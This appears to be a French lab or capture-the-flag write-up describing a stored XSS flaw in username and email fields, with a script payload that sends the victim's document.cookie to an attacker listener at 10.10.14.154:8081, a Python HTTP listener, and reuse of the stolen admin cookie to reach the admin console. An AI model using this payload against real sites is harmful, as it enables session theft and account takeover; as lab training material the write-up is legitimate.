---
icon: code
---

# XSS - vol du cookie de session

## Vulnérabilité XSS

L’application accepte les champs _nom d’utilisateur_ et _email_ sans filtrage approprié. Cela permet l’injection de scripts malveillants.

<figure><img src="../../.gitbook/assets/{7E675F74-A87C-400F-8F48-032113ADFC7A}.png" alt=""><figcaption></figcaption></figure>

**Payload XSS**

On crée un utilisateur avec le nom suivant :

```javascript
<script>document.location='http://10.10.14.154:8081/?c='+document.cookie;</script>
```

**Réception du cookie admin**

On écoute sur le port 8081 :

```bash
python -m http.server 8081
```

<figure><img src="../../.gitbook/assets/{D2B4E367-F711-49BC-8357-6FCD46C36B45}.png" alt=""><figcaption></figcaption></figure>

Une fois le cookie capturé, on obtient la session de l’administrateur :

<figure><img src="../../.gitbook/assets/image (2934).png" alt=""><figcaption></figcaption></figure>

On modifie notre cookie de session pour celui de l’admin et accédons à la **console d'administration**.

<figure><img src="../../.gitbook/assets/image (2935).png" alt=""><figcaption></figcaption></figure>
